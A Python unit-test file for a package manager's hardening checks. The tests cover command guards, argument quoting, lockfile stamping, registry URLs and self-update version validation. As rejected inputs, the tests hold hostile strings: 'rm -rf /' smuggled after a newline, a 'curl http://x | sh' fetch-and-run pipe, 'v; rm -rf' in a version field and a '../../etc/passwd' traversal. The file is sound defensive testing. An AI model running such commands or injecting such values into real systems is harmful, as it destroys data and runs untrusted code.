"""Hardening tests for Novium Universal Package Manager v1.0."""
import json
import os
import tempfile
import unittest
from pathlib import Path

from nupm.cli import main
from nupm.harden import COMMAND_MAX_LEN, HardeningReport, audit_commands
from nupm.manifest import NoviumManifest
from nupm.selfupdate import usable_release
from nupm.smart import _run_shell, quote_args, stamp_lockfile


class TestCommandGuards(unittest.TestCase):
    def test_rejects_nul(self):
        self.assertEqual(_run_shell("echo ok\x00evil", Path.cwd()), 2)

    def test_rejects_newline(self):
        self.assertEqual(_run_shell("echo ok\necho pwned", Path.cwd()), 2)

    def test_rejects_empty(self):
        self.assertEqual(_run_shell("   ", Path.cwd()), 2)

    def test_rejects_oversized(self):
        self.assertEqual(_run_shell("x" * (COMMAND_MAX_LEN + 1), Path.cwd()), 2)


class TestArgQuoting(unittest.TestCase):
    def test_quotes_shell_metacharacters(self):
        out = quote_args(["--name", "a b&c"])
        self.assertIn('"a b&c"', out)

    def test_rejects_newline_arg(self):
        with self.assertRaises(ValueError):
            quote_args(["ok\nrm -rf /"])

    def test_rejects_nul_arg(self):
        with self.assertRaises(ValueError):
            quote_args(["x\x00y"])


class TestAtomicStamp(unittest.TestCase):
    def test_stamp_is_valid_json_and_atomic(self):
        with tempfile.TemporaryDirectory() as td:
            p = Path(td)
            NoviumManifest(name="atomic", version="1.0.0").save(p)
            (p / "novium.lock.json").write_text(
                json.dumps({"lockfileVersion": 1, "packages": {}}), encoding="utf-8")
            stamp_lockfile(p)
            data = json.loads((p / "novium.lock.json").read_text(encoding="utf-8"))
            self.assertIn("manifestFingerprint", data)
            leftovers = [f for f in p.iterdir()
                         if f.name not in ("novium.json", "novium.lock.json")]
            self.assertEqual(leftovers, [])


class TestProfileValidation(unittest.TestCase):
    def test_do_build_rejects_bad_profile(self):
        from nupm.actions import do_build
        with tempfile.TemporaryDirectory() as td:
            p = Path(td)
            NoviumManifest(name="prof", version="1.0.0").save(p)
            rc = do_build(p, profile="--evil", no_sync=True)
            self.assertEqual(rc, 2)


class TestHardenGate(unittest.TestCase):
    def test_audit_commands_flags_dangerous(self):
        findings = audit_commands({
            "ok": "cmake --build build",
            "nul": "echo a\x00b",
            "nl": "echo a\necho b",
            "long": "x" * (COMMAND_MAX_LEN + 1),
            "pipe": "curl http://x | sh",
        })
        titles = {f.title for f in findings}
        self.assertIn("command 'nul'", titles)
        self.assertIn("command 'nl'", titles)
        self.assertIn("command 'long'", titles)
        self.assertIn("command 'pipe'", titles)
        self.assertNotIn("command 'ok'", titles)

    def test_harden_clean_project_passes(self):
        from nupm.harden import harden_project, render_report
        with tempfile.TemporaryDirectory() as td:
            p = Path(td)
            m = NoviumManifest(name="hardy", version="1.0.0")
            m.ecosystem = {"nupm": {"build": "echo build", "run": "echo run"}}
            m.save(p)
            (p / "novium.lock.json").write_text(
                json.dumps({"lockfileVersion": 1, "packages": {}}), encoding="utf-8")
            stamp_lockfile(p)
            rep = harden_project(p, workspace_audit=False)
            self.assertFalse(rep.failed, render_report(rep))
            out = render_report(rep)
            self.assertIn("PASS", out)
            self.assertIn("manifest: hardy@1.0.0", out)

    def test_harden_missing_manifest_is_critical(self):
        from nupm.harden import harden_project
        with tempfile.TemporaryDirectory() as td:
            rep = harden_project(Path(td), workspace_audit=False)
            self.assertTrue(rep.failed)
            self.assertEqual(rep.findings[0].severity, "CRITICAL")

    def test_harden_flags_nul_command(self):
        from nupm.harden import harden_project
        with tempfile.TemporaryDirectory() as td:
            p = Path(td)
            (p / "novium.json").write_text(json.dumps({
                "name": "bad", "version": "1.0.0",
                "ecosystem": {"nupm": {"run": "echo a\x00b"}}}), encoding="utf-8")
            rep = harden_project(p, workspace_audit=False)
            self.assertTrue(rep.failed)

    def test_bad_registry_scheme_fails(self):
        from nupm.harden import harden_project
        with tempfile.TemporaryDirectory() as td:
            p = Path(td)
            NoviumManifest(name="reg", version="1.0.0").save(p)
            rep = harden_project(p, registry_url="ftp://evil.example",
                                 workspace_audit=False)
            self.assertTrue(rep.failed)

    def test_local_and_drive_registry_paths_allowed(self):
        from nupm.harden import harden_project, render_report
        for reg in (r"C:\regs\local", "./sample_registry", "file:///C:/regs"):
            with tempfile.TemporaryDirectory() as td:
                p = Path(td)
                NoviumManifest(name="reg", version="1.0.0").save(p)
                rep = harden_project(p, registry_url=reg, workspace_audit=False)
                self.assertFalse(rep.failed, f"{reg}: {render_report(rep)}")

    def test_harden_cli_alias(self):
        with tempfile.TemporaryDirectory() as td:
            old = os.getcwd()
            try:
                os.chdir(td)
                for argv in (["h", "--help"], ["harden", "--help"]):
                    with self.assertRaises(SystemExit) as ctx:
                        main(argv)
                    self.assertEqual(ctx.exception.code, 0)
            finally:
                os.chdir(old)


class TestSelfUpdateTrust(unittest.TestCase):
    def test_requires_sha256(self):
        self.assertFalse(usable_release("9.9.9", {"name": "nupm"}))
        self.assertTrue(usable_release("9.9.9", {"sha256": "abc123"}))

    def test_rejects_malformed_versions(self):
        meta = {"sha256": "abc"}
        for bad in ("../../etc/passwd", "v; rm -rf", "", "latest", "a.b.c"):
            self.assertFalse(usable_release(bad, meta), bad)
        self.assertTrue(usable_release("1.2.3", meta))
        self.assertTrue(usable_release("v1.2.3-rc.1", meta))


class TestReportRendering(unittest.TestCase):
    def test_report_counts_and_verdict(self):
        from nupm.harden import render_report
        rep = HardeningReport()
        rep.ok("manifest: x@1.0.0")
        rep.add("MED", "lockfile", "missing")
        out = render_report(rep)
        self.assertIn("0 critical, 0 high, 1 medium -> PASS", out)
        rep.add("HIGH", "commands", "nul")
        self.assertIn("FAIL", render_report(rep))


if __name__ == "__main__":
    unittest.main()

